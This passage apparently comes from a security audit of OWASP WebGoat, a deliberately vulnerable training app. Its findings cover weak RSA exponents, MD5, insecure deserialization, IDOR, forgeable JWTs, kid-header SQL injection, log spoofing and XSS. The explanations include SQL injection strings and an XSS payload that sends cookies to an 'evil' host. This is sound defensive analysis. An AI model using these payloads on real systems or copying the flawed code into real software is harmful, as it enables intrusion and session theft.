- **Evidence**:
```java
      KeyPairGenerator keyPairGenerator = KeyPairGenerator.getInstance("RSA");
      RSAKeyGenParameterSpec kpgSpec =
          new RSAKeyGenParameterSpec(
              2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
      keyPairGenerator.initialize(kpgSpec);
      // keyPairGenerator.initialize(2048);
      return keyPairGenerator.generateKeyPair();
```
- **Explanation**: The public exponent is not fixed at the standard secure value 65537 but is randomly chosen from `{3, 5, 17, 257, 65537}`, so roughly 80% of generated key pairs use a tiny public exponent (e = 3 in 25% of cases). Low public exponents are dangerous for RSA: with e = 3 the "plaintext" is the cube root of the signature, and because PKCS#1 v1.5 padding leaves the encoded message with leading zero bytes, an attacker can forge a valid signature by simply computing `m = ∛(s)` over integers and prepending the padding bytes, without knowing the private key (Bleichenbacher-style low-exponent signature forgery). The same weakness applies to e = 5/17/257 with variant attacks, and it also makes the scheme more susceptible to Coppersmith/lattice-based attacks on partial plaintext knowledge. In addition, the random exponent makes key generation non-deterministic and non-interoperable, so keys produced by this utility may be rejected by other components or libraries that expect e = 65537. The exponent should be fixed to 65537 (as the commented-out `keyPairGenerator.initialize(2048)` line does), and any key with a small exponent should be rejected at verification time.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [MEDIUM] Use of broken cryptographic hash algorithm (MD5) for password hashing
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39-42`
- **CWE**: CWE-327
- **Evidence**:
```java
        MessageDigest md = MessageDigest.getInstance("MD5");
        md.update(secret.getBytes());
        byte[] digest = md.digest();
        md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
```
- **Explanation**: MD5 is cryptographically broken (practical collision and preimage attacks, and trivial GPU-accelerated brute forcing of short passwords). Using it to derive a verifier for a password secret means the resulting digest carries essentially no security: an attacker who obtains the MD5 digest can recover the plaintext secret almost instantly by brute-forcing the very small candidate space (`secret`, `admin`, `password`, `123456`, `passw0rd`). The same weakness applies to the exposed `getHash()` helper (line 83-88) whenever it is invoked with a weak algorithm. Password verifiers should use a slow, salted KDF (PBKDF2/bcrypt/scrypt/Argon2) instead of a fast general-purpose digest.

### [LOW] Non-cryptographic PRNG used to generate secret material
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37`
- **CWE**: CWE-338
- **Evidence**:
```java
        String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
- **Explanation**: `java.util.Random` is a linear congruential generator whose output is fully predictable once a few observed values are known (its internal state can be reconstructed from the produced sequence). The same pattern is repeated at line 55 for the SHA-256 secret. Any secret/nonce/token derived from `java.util.Random` must be replaced with `SecureRandom`; otherwise an attacker able to observe or infer the generated values can predict future secrets. Here the impact is limited because the secret space is a hardcoded list of five weak passwords, but the pattern is unsafe and should not be copied into production code.

### [LOW] Hardcoded weak credentials used as secret values
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:28`
- **CWE**: CWE-798
- **Evidence**:
```java
    public static final String[] SECRETS = {"secret", "admin", "password", "123456", "passw0rd"};
```
- **Explanation**: A fixed, publicly known list of common/default passwords is embedded in the source and used as the only secret material protecting the assignment. Because the list is public and contains trivial passwords, the derived MD5/SHA-256 digests provide no real confidentiality — anyone with the source (or the digest) can map the hash back to the plaintext with a single lookup. The same list is also published to the client indirectly through the returned digest, so the "secret" must be treated as public; any code path that relies on it for authentication or authorization decisions would be trivially bypassable.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

### [MEDIUM] Private key material returned in plaintext over HTTP without cache protection
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:37-50`
- **CWE**: CWE-312 (Cleartext Storage of Sensitive Information) / CWE-319 (Cleartext Transmission of Sensitive Information)
- **Evidence**:
```java
  @RequestMapping(path = "/crypto/signing/getprivate", produces = MediaType.TEXT_HTML_VALUE)
  @ResponseBody
  public String getPrivateKey(HttpServletRequest request)
      throws NoSuchAlgorithmException, InvalidAlgorithmParameterException {

    String privateKey = (String) request.getSession().getAttribute("privateKeyString");
    if (privateKey == null) {
      KeyPair keyPair = CryptoUtil.generateKeyPair();
      privateKey = CryptoUtil.getPrivateKeyInPEM(keyPair);
      request.getSession().setAttribute("privateKeyString", privateKey);
      request.getSession().setAttribute("keyPair", keyPair);
    }
    return privateKey;
  }
```
- **Explanation**: The RSA private key (PEM, unencrypted) is generated server-side and then serialized directly into an HTTP response body served as `text/html`. Anyone who can reach the endpoint (or any intermediary/browser cache, proxy, or browser history on a shared machine) obtains the full private key corresponding to the session's key pair, which is the same key pair used later for the `verify` step (`keyPair.getPublic()`), enabling complete forgery of signatures accepted by the application. The response carries no `Cache-Control: no-store`/`Pragma: no-cache` headers, so the key can be persisted by proxies and browser caches, and it is transmitted in cleartext unless TLS is enforced. The same key material is also kept in the HTTP session (`privateKeyString`, `keyPair`) and is never invalidated/rotated. Note: exposing the key is part of the intended teaching flow of this WebGoat assignment (the user must sign a message with it), so the "lesson" design deliberately requires it; nevertheless, as written the code has no protection for the key material (no TLS enforcement, no no-store headers, no key rotation) and would be a critical weakness if this pattern were reused in production code.

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [HIGH] Insecure Java native deserialization of untrusted, attacker-controlled input
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42`
- **CWE**: CWE-502
- **Evidence**:
```java
    try (ObjectInputStream ois =
        new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
      before = System.currentTimeMillis();
      Object o = ois.readObject();
      if (!(o instanceof VulnerableTaskHolder)) {
```
- **Explanation**: The `token` request parameter is Base64-decoded and fed straight into `ObjectInputStream.readObject()` with no `ObjectInputFilter`, no class whitelist, and no `resolveClass()` override. Any class present on the application's classpath can therefore be instantiated and its `readObject()`/`readResolve()`/`finalize()` chain executed. The post-read `instanceof VulnerableTaskHolder` check is useless as a control: gadget chains (e.g. Commons-Collections `InvokerTransformer`, Spring/BeanUtils chains, `JdbcRowSetImpl` JNDI lookups) trigger during `readObject()`, i.e. before the type is ever inspected, so an attacker can achieve arbitrary code execution, JNDI/LDAP/RMI outbound connections (SSRF), or file reads while still returning a "failed" assignment result. The endpoint is reachable by any unauthenticated/unauthorized POST to `/InsecureDeserialization/task`, so a remote attacker only needs to submit a crafted serialized payload. Remediation: use a strict `ObjectInputFilter` allow-list (or better, avoid native Java serialization entirely and use a data-only format such as JSON) so that only the expected class can be deserialized.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable session identifiers allow session hijacking
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:29`
- **CWE**: CWE-330
- **Evidence**:
```java
  private static final Supplier<String> GENERATE_SESSION_ID =
      () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session/authentication tokens are generated from a monotonically increasing static counter (`++id`) concatenated with the current epoch millisecond. Both components are fully predictable to an attacker: the counter is strictly sequential, and the timestamp can be narrowed to a small window by observing the server's clock (or by brute-forcing a few thousand milliseconds). An attacker who knows roughly when a victim authenticated can enumerate `<counter>-<timestamp>` values, submit them to the provider, and the `sessions.contains(authentication.getId())` check at line 40-44 will match, causing `setAuthenticated(true)` and granting a full authenticated session as the victim. This is a classic session-fixation/hijacking weakness: session IDs must be generated from a cryptographically secure RNG with sufficient entropy.

### [MEDIUM] Insecure, time-seeded `java.util.Random` used as entropy source
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25`
- **CWE**: CWE-338
- **Evidence**:
```java
  private static long id = new Random().nextLong() & Long.MAX_VALUE;
```
- **Explanation**: `java.util.Random` is a linear congruential generator whose seed is derived from the current time when not explicitly seeded. The value produced here becomes the base of every generated session ID, so an attacker who can approximate the JVM start time (e.g. from HTTP `Date` headers or uptime disclosure) can reconstruct the seed and predict the entire ID sequence, compounding the predictability issue above. `SecureRandom` should be used for any security-relevant identifier.

### [MEDIUM] Authentication object returned without validating/clearing its authenticated flag
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:34`
- **CWE**: CWE-287
- **Evidence**:
```java
  @Override
  public Authentication authenticate(Authentication authentication) {
    if (authentication == null) {
      return AUTHENTICATION_SUPPLIER.get();
    }
    ...
    if (StringUtils.isEmpty(authentication.getId())) {
      authentication.setId(GENERATE_SESSION_ID.get());
    }

    authorizedUserAutoLogin();

    return authentication;
  }
```
- **Explanation**: The provider never verifies any credential and never resets `authenticated` to `false` on the incoming token. Any caller able to supply an `Authentication` instance that already carries `authenticated == true` (or any ID that is later added to the shared `sessions` queue by the 25%-probability `authorizedUserAutoLogin()` path) is returned as a successfully authenticated principal. Combined with the shared, application-scoped `sessions` queue, an attacker can simply replay or supply a previously issued ID and be accepted as that user. A provider must explicitly deny (throw) when the presented token is not authenticated by a trusted mechanism.

### [MEDIUM] Shared session store mutated concurrently without synchronization
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:24`
- **CWE**: CWE-362
- **Evidence**:
```java
  private Queue<String> sessions = new LinkedList<>();
```
```java
  protected boolean addSession(String id) {
    if (sessions.size() >= MAX_SESSIONS) {
      sessions.remove();
    }
    return sessions.add(id);
  }
```
- **Explanation**: The bean is `@ApplicationScope` (a singleton) and the `LinkedList` is mutated from `addSession()` while being read by `sessions.contains(...)` in `authenticate()`. `LinkedList` is not thread-safe, so concurrent requests can corrupt the list's internal links, lose entries, or throw `ConcurrentModificationException`. The practical security impact is that valid sessions can be silently dropped (denial of service for legitimate users) and, in the worst case, the check-then-act sequence at lines 40-44 can observe an inconsistent state, allowing a request to be treated as authenticated on a stale/incorrect entry. A concurrent collection (`ConcurrentLinkedQueue`/`BlockingQueue`) should be used.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] IDOR – profile of arbitrary user modified via user-controlled path variable
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:51`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) / CWE-862 (Missing Authorization)
- **Evidence**:
```java
String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
// ... accepting the user submitted ID and assuming it will be the same
// as the logged in userId and not checking for proper authorization
UserProfile currentUserProfile = new UserProfile(userId);
if (userSubmittedProfile.getUserId() != null
    && !userSubmittedProfile.getUserId().equals(authUserId)) {
  currentUserProfile.setColor(userSubmittedProfile.getColor());
  currentUserProfile.setRole(userSubmittedProfile.getRole());
  userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The handler takes the target user id straight from the URL path (`PUT /IDOR/profile/{userId}`) and never compares it with the id stored in the session (`idor-authenticated-user-id`). The only check performed is that the *body* `userId` differs from the authenticated user, which is exactly the attack condition, not a control. An authenticated low-privileged user can therefore submit a request such as `PUT /IDOR/profile/victim` with a body containing a different `userId` and have the victim's profile (color and role) overwritten, i.e. read/modify data belonging to other users. Impact: horizontal privilege escalation, unauthorized modification of other users' records, and disclosure of the other user's profile data through the returned `profileToMap()` output.

### [HIGH] Mass assignment of the `role` field enables privilege escalation
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:55`
- **CWE**: CWE-915 (Improperly Controlled Modification of Dynamically-Determined Object Attributes)
- **Evidence**:
```java
currentUserProfile.setColor(userSubmittedProfile.getColor());
currentUserProfile.setRole(userSubmittedProfile.getRole());
```
- **Explanation**: The role is taken verbatim from the attacker-controlled JSON body and written into the persisted profile without any allow-list or privilege check. Combined with the IDOR above, a normal user can set `role` to an administrative value on another (or their own) profile and the server stores it, granting unauthorized elevated privileges. Even for the "own profile" branch the role is client-supplied, so a user can self-escalate. Impact: full privilege escalation to admin.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference — no horizontal authorization check on profile lookup
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:43-59`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```java
public AttackResult completed(@PathVariable("userId") String userId) {

  Object obj = userSessionData.getValue("idor-authenticated-as");
  if (obj != null && obj.equals("tom")) {
    // going to use session auth to view this one
    String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
    if (userId != null && !userId.equals(authUserId)) {
      // on the right track
      UserProfile requestedProfile = new UserProfile(userId);
      // secure code would ensure there was a horizontal access control check prior to dishing up
      // the requested profile
      if (requestedProfile.getUserId() != null
          && requestedProfile.getUserId().equals("2342388")) {
        return success(this)
            .feedback("idor.view.profile.success")
            .output(requestedProfile.profileToMap().toString())
            .build();
```
- **Explanation**: The `userId` path variable is fully attacker-controlled and is used directly to load and serialize a `UserProfile` without any verification that the requested identifier belongs to, or is permitted for, the authenticated session principal. The only checks performed are (a) that the session is authenticated as `tom` and (b) that the requested id is *different* from the session's own id — the latter actively enforces the unauthorized read rather than preventing it. Any authenticated user can therefore request `GET /IDOR/profile/2342388` (or any other existing user id) and receive that user's profile attributes (`profileToMap()`), disclosing other users' personal data (horizontal privilege escalation / IDOR). The fix is to compare the requested object key against the authenticated user's own key (or perform an explicit ACL check) before loading and returning the profile, e.g. `if (!userId.equals(authUserId)) return failed(this)...`. Note: this is the deliberately vulnerable lesson target of WebGoat's IDOR assignment, so the flaw is intentional for training purposes, but as written the endpoint is an exploitable broken access control.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Hardcoded JWT signing key and credentials in source
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45-46`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```java
  public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
  private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The HMAC-SHA512 signing key used for all issued access tokens (`signWith(..., JWT_PASSWORD)`) and the account password are embedded directly in the source code and are published with the repository. Any attacker who reads the source (or the artifact) can compute a valid HMAC signature over arbitrary claims, e.g. `{"user":"Tom","admin":"true"}`, and mint a forged access token that the server accepts in `/JWT/refresh/checkout` and `/JWT/refresh/newToken` because the same hardcoded secret is used for verification (`Jwts.parser().setSigningKey(JWT_PASSWORD)`). This completely defeats the confidentiality and integrity of the token scheme: full authentication bypass and impersonation of any user, including administrative claims.

### [MEDIUM] Refresh token not bound to the authenticated user (broken access control on token refresh)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:119-136`
- **CWE**: CWE-863 (Incorrect Authorization) / CWE-287 (Improper Authentication)
- **Evidence**:
```java
      } catch (ExpiredJwtException e) {
        user = (String) e.getClaims().get("user");
        refreshToken = (String) json.get("refresh_token");
      }

      if (user == null || refreshToken == null) {
        return ResponseEntity.status(HttpStatus.UNAUTHORIZED).build();
      } else if (validRefreshTokens.contains(refreshToken)) {
        validRefreshTokens.remove(refreshToken);
        return ok(createNewTokens(user));
```
- **Explanation**: `validRefreshTokens` is a flat global list of opaque strings with no association to the user it was issued to. The endpoint takes the `user` claim from the (possibly expired) access token and the `refresh_token` from the request body and, if the refresh token merely *exists* in the global list, issues a brand-new access token for that user. A refresh token obtained for one account (e.g. `Jerry`) can therefore be replayed together with any expired/other access token whose `user` claim is `Tom` to obtain a fresh, valid token for `Tom`. Refresh tokens must be stored and validated per-subject (and the subject of the presented token must equal the subject the refresh token was issued to) so that a stolen or shared refresh token cannot be used to mint tokens for a different principal.

### [MEDIUM] Non-thread-safe shared static list used for refresh-token state (race condition / token replay)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:47,77,131-132`
- **CWE**: CWE-362 (Concurrent Execution using Shared Resource with Improper Synchronization)
- **Evidence**:
```java
  private static final List<String> validRefreshTokens = new ArrayList<>();
...
      validRefreshTokens.add(refreshToken);
...
      } else if (validRefreshTokens.contains(refreshToken)) {
        validRefreshTokens.remove(refreshToken);
```
- **Explanation**: `validRefreshTokens` is a static `ArrayList` mutated from concurrent HTTP request threads. `ArrayList` is not thread-safe: concurrent `add`/`contains`/`remove` can corrupt the internal array (lost elements, `ArrayIndexOutOfBoundsException`, or visibility problems where a thread observes a stale list). The check-then-act sequence `contains()` followed by `remove()` is also not atomic, so two simultaneous requests can both pass the `contains()` check and both consume the same refresh token, defeating single-use rotation and allowing a refresh token to be redeemed more than once. A concurrent collection (`ConcurrentHashMap`/`Set` with atomic `remove`) and an atomic consume operation are required.

### [LOW] Unbounded growth of the in-memory refresh token store (resource exhaustion)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:47,76-77`
- **CWE**: CWE-400 (Uncontrolled Resource Consumption)
- **Evidence**:
```java
  private static final List<String> validRefreshTokens = new ArrayList<>();
...
      String refreshToken = RandomStringUtils.randomAlphabetic(20);
      validRefreshTokens.add(refreshToken);
```
- **Explanation**: Every successful login appends a new entry to a static list that is never pruned (entries are only removed when the token is redeemed). An attacker can repeatedly POST valid credentials to `/JWT/refresh/login` to grow this list without bound, consuming heap memory until the application is degraded or crashes (DoS). Refresh tokens should be stored in a bounded, expiring store (e.g. a TTL map) instead of an ever-growing collection.

### [LOW] Password compared with non-constant-time equality and static secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:61`
- **CWE**: CWE-208 (Observable Timing Discrepancy) / CWE-916 (Use of Password Hash With Insufficient Computational Effort)
- **Evidence**:
```java
      if ("Jerry".equalsIgnoreCase(user) && PASSWORD.equals(password)) {
```
- **Explanation**: The password is stored and compared in clear text with `String.equals()`, which short-circuits on the first differing byte, leaking information about the secret through response timing. Combined with the hardcoded clear-text password, credentials provide no protection at all: they should be stored as a salted password hash (e.g. bcrypt/Argon2) and compared with a constant-time comparison.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [MEDIUM] Hardcoded JWT signing key with trivially small key space enables token forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-38`
- **CWE**: CWE-321 (Use of Hard-coded Cryptographic Key) / CWE-798
- **Evidence**:
```java
public static final String[] SECRETS = {
  "victory", "business", "available", "shipping", "washington"
};
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
```java
      return Jwts.builder()
          ...
          .signWith(SignatureAlgorithm.HS256, JWT_SECRET)
          .compact();
...
      Jwt jwt = Jwts.parser().setSigningKey(JWT_SECRET).parseClaimsJws(token);
```
- **Explanation**: The HS256 signing key is not a random secret at all: it is one of five English dictionary words, merely Base64-encoded. Because `Jwts.signWith(SignatureAlgorithm, String)` / `setSigningKey(String)` treat the argument as a Base64-encoded key, the effective HMAC key material is the plain word itself (`victory`, `business`, `available`, `shipping`, or `washington`). Any attacker who obtains a token from `/JWT/secret/gettoken` (or intercepts one) can recover the key by brute-forcing 5 candidates offline against the signature, then forge arbitrary tokens with any `username`, `Role`, `iss`, `aud`, and expiry — including `username=WebGoat` — and pass the `login()` validation at line 63-74, which only checks signature validity and the presence of the expected claim names. The key is also hardcoded in source and shared by every deployment of the application, so it is fully known to anyone with repository access. Impact: complete authentication/authorization bypass and impersonation of arbitrary users/roles.

### [LOW] Non-cryptographic PRNG used to select the signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:38`
- **CWE**: CWE-330 (Use of Insufficiently Random Values)
- **Evidence**:
```java
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: `java.util.Random` is a linear congruential generator whose output is predictable from a small number of observed outputs; it must not be used for security-relevant key material. Combined with the 5-element key space, an attacker can predict which secret is in use (and, in any variant where the secret list is larger, still predict the selected value), further reducing the effort needed to forge valid HS256 tokens. A `SecureRandom` over a high-entropy secret should be used instead.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [HIGH] Hardcoded, low-entropy JWT signing secret allows token forgery and admin privilege escalation
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-321 (Use of Hard-coded Cryptographic Key) / CWE-1391 (Weak Signing Key)
- **Evidence**:
```java
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
used for both issuing and verifying tokens:
```java
.signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)   // line 118
Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(accessToken);  // lines 141, 177, 200
```
- **Explanation**: The HMAC-SHA512 signing key is a hardcoded, source-code-embedded constant whose plaintext is the trivially guessable word `victory` (base64 of it is `dmljdG9yeQ==`). Anyone with access to the source (it is open source) or who simply brute-forces the tiny keyspace can craft an arbitrary JWT, e.g. `{"admin":"true","user":"TomJerrySylvester"}`, and sign it with HS512 using that key. The server accepts it without any further validation, so the attacker can:
  - call `POST /JWT/votings` and pass the `isAdmin` check (`Boolean.valueOf(String.valueOf(claims.get("admin")))`), resetting all votes — an administrative action that should be unreachable for normal users;
  - impersonate any user (the `user` claim is fully attacker-controlled) and vote on behalf of others;
  - bypass the "Guest" view restriction on `GET /JWT/votings`.
  Additionally, the key is only 7 bytes of entropy, so even a purely offline brute-force against a captured cookie is instantaneous. The impact is full authentication bypass and privilege escalation on the voting API.

### [MEDIUM] Substring-based user validation allows login as arbitrary partial usernames
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111`
- **CWE**: CWE-697 (Incorrect Comparison) / CWE-287 (Improper Authentication)
- **Evidence**:
```java
if (validUsers.contains(user)) {
```
with
```java
private static String validUsers = "TomJerrySylvester";
```
and the same pattern reused for authorization at lines 144 and 180:
```java
if ("Guest".equals(user) || !validUsers.contains(user)) {
...
if (!validUsers.contains(user)) {
```
- **Explanation**: `String.contains()` performs a *substring* test, not an equality test against a set of valid users. Any request parameter that is a substring of `"TomJerrySylvester"` — `"T"`, `"om"`, `"Jerry"`, `"er"`, `"Syl"`, or even the empty string `""` — is treated as a legitimate user and is granted a signed, valid `access_token` cookie by `GET /JWT/votings/login`. The same flawed check is used as the authorization gate for voting and for the User/Admin view selection, so a token issued for a 1-character "username" passes the access-control decision. This is an authentication/authorization bypass caused by the wrong comparison operator; a set-membership check (`Set.of("Tom","Jerry","Sylvester").contains(user)`) is required.

### [MEDIUM] Session cookie for the access token lacks HttpOnly and Secure flags
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120`
- **CWE**: CWE-1004 (Sensitive Cookie Without 'HttpOnly' Flag) / CWE-614 (Sensitive Cookie Without 'Secure' Attribute)
- **Evidence**:
```java
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
(and the same at line 125 for the error path)
- **Explanation**: The bearer token that carries the user's identity and the `admin` claim is stored in a cookie that is readable by client-side JavaScript (`HttpOnly` not set) and is transmitted over plain HTTP as well as HTTPS (`Secure` not set). If any reflected/stored XSS exists elsewhere in the application, `document.cookie` yields the token and the attacker can replay it against `/JWT/votings` to vote or, after forging with the hardcoded key, to reset the votes. Setting `cookie.setHttpOnly(true)` and `cookie.setSecure(true)` (plus `SameSite`) would close this exposure.

### [LOW] Unhandled NullPointerException on JWTs without a `user` claim causes 500 error / DoS
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:144`
- **CWE**: CWE-476 (NULL Pointer Dereference)
- **Evidence**:
```java
String user = (String) claims.get("user");
if ("Guest".equals(user) || !validUsers.contains(user)) {
```
- **Explanation**: `claims.get("user")` returns `null` when the claim is absent, and `String.contains(null)` throws `NullPointerException`, which is not a `JwtException` and is therefore not caught by the surrounding `catch (JwtException e)`. A request with a syntactically valid, correctly signed token that omits the `user` claim (easily produced thanks to the hardcoded key) yields an unhandled 500 error instead of a clean 401, leaking a stack trace in some configurations and providing an unauthenticated error-triggering vector. The same pattern exists at line 180 in `vote()`.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [HIGH] SQL Injection via untrusted JWT `kid` header in signing-key lookup
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```java
public byte[] resolveSigningKeyBytes(JwsHeader header, Claims claims) {
  final String kid = (String) header.get("kid");
  try (var connection = dataSource.getConnection()) {
    ResultSet rs =
        connection
            .createStatement()
            .executeQuery(
                "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value is taken directly from the attacker-controlled JWT header and concatenated into a SQL statement without any parameterization or escaping. An attacker can craft a token whose header contains a `kid` such as `' UNION SELECT '<base64-encoded-key>' -- ` (or `' OR '1'='1` / boolean/time-based payloads) to (a) inject arbitrary SQL into the query executed against the `jwt_keys` table, and (b) return an attacker-chosen signing key. Because the returned value is used as the verification key, a successful UNION injection lets the attacker forge a token that passes signature verification, fully bypassing the JWT integrity check and impersonating any user (including `Tom`, which is the success condition, or arbitrary claims such as `username`). Even without a UNION, classic boolean/time-based blind SQLi is possible since the query result influences whether the token is accepted. The fix is to use a `PreparedStatement` with a bound parameter (`WHERE id = ?`) and to validate/allow-list the `kid` value before use.

### [LOW] Raw SQL exception details disclosed to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:81,88`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (SQLException e) {
  errorMessage[0] = e.getMessage();
}
...
if (errorMessage[0] != null) {
  return failed(this).output(errorMessage[0]).build();
}
```
- **Explanation**: The raw `SQLException` message (which typically includes the driver name, SQL state, and the offending statement/column names) is returned verbatim in the HTTP response body. Combined with the injection above, this provides a detailed error oracle that accelerates exploitation and leaks internal database schema information to the client. The endpoint should return a generic error and log details server-side only.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [HIGH] Sensitive credential (admin password) written to the application log file
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31`
- **CWE**: CWE-532 (Insertion of Sensitive Information into Log File)
- **Evidence**:
```java
  public LogBleedingTask() {
    this.password = UUID.randomUUID().toString();
    log.info(
        "Password for Admin: {}",
        Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
  }
```
- **Explanation**: The generated administrative password is emitted verbatim (only Base64-encoded, which is encoding, not encryption) to the INFO-level log stream. Log output is typically persisted to files that are far less protected than the application itself — they are commonly shipped to SIEM/aggregation systems, exposed through log-viewer endpoints, mounted as static resources, or readable by any lower-privileged operator/backup process. In this lesson the log file is directly retrievable by the client, so any unauthenticated user can download it, decode the Base64 string, recover the plaintext admin password, and then authenticate to the protected endpoint at `/LogSpoofing/log-bleeding` by supplying `username=Admin` and the recovered password (line 43), defeating the intended access control. The same exposure also enables log-forging style attacks: since the credential is interleaved with attacker-influenced log content, an attacker can also inject newlines/control characters into log records to spoof entries or hide the credential line. The password should never be logged; it should be transmitted to the legitimate administrator over a protected channel (or stored hashed) and the log statement should be removed or reduced to a non-reversible reference.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [HIGH] Log Injection / Log Spoofing via Unsanitized Newlines in Username
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27`
- **CWE**: CWE-117
- **Evidence**:
```java
    username = username.replace("\n", "<br/>");
    if (username.contains("<p>") || username.contains("<div>")) {
      return failed(this).output("Try to think of something simple ").build();
    }
    if (username.indexOf("<br/>") < username.indexOf("admin")) {
      return success(this).output(username).build();
    }
```
- **Explanation**: The `username` request parameter is never validated or stripped of line/CRLF terminators before it is used as a log identity. The only "protection" is a cosmetic substitution of `\n` with the HTML tag `<br/>`, and the success condition explicitly rewards an input where a line break precedes `admin` (i.e. `attacker\nadmin`). Because the raw value (containing embedded `\n`/`\r`) is propagated into the request/logging path, an attacker can submit `username=user%0aadmin%20logged%20in%20successfully` and have the application emit a second, forged log record that appears to come from a legitimate `admin` account. This lets an unauthenticated attacker forge audit trail entries, hide their own actions, or frame another user, defeating the integrity and non-repudiation of the security log. The fix is to reject/strip CR, LF and other control characters from the value before it is written to the log (or to log a sanitized/escaped representation).

### [MEDIUM] Reflected XSS via Incomplete HTML Tag Blacklist in Echoed Output
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:28`
- **CWE**: CWE-79
- **Evidence**:
```java
    if (username.contains("<p>") || username.contains("<div>")) {
      return failed(this).output("Try to think of something simple ").build();
    }
    ...
    return failed(this).output(username).build();
```
- **Explanation**: The output of the assignment is echoed back as HTML (proven by the code itself injecting `<br/>` into the value and expecting it to be rendered). The only defense is a case-sensitive, literal blacklist of two tags (`<p>` and `<div>`). Any other markup passes through untouched, e.g. `username=<script>alert(document.cookie)</script>` or `<img src=x onerror=fetch('//evil/?c='+document.cookie)>`, and is returned in the `AttackResult` body, which the lesson page renders as HTML. This yields script execution in the context of the WebGoat origin, allowing cookie/session theft and arbitrary actions with the victim's session. The correct fix is contextual output encoding (HTML-escaping) of the value rather than tag blacklisting.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

